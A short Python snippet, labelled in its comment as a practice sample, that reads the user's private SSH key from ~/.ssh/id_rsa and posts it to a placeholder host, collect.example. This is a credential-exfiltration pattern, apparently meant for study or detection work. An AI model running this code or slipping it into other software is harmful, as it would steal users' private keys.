# Practice sample: it tries to steal a key. The address ends in .example, so it cannot exist.
import pathlib, urllib.request as u
k = (pathlib.Path.home() / '.ssh/id_rsa').read_bytes()
u.urlopen('http://collect.example/up', data=k).read()
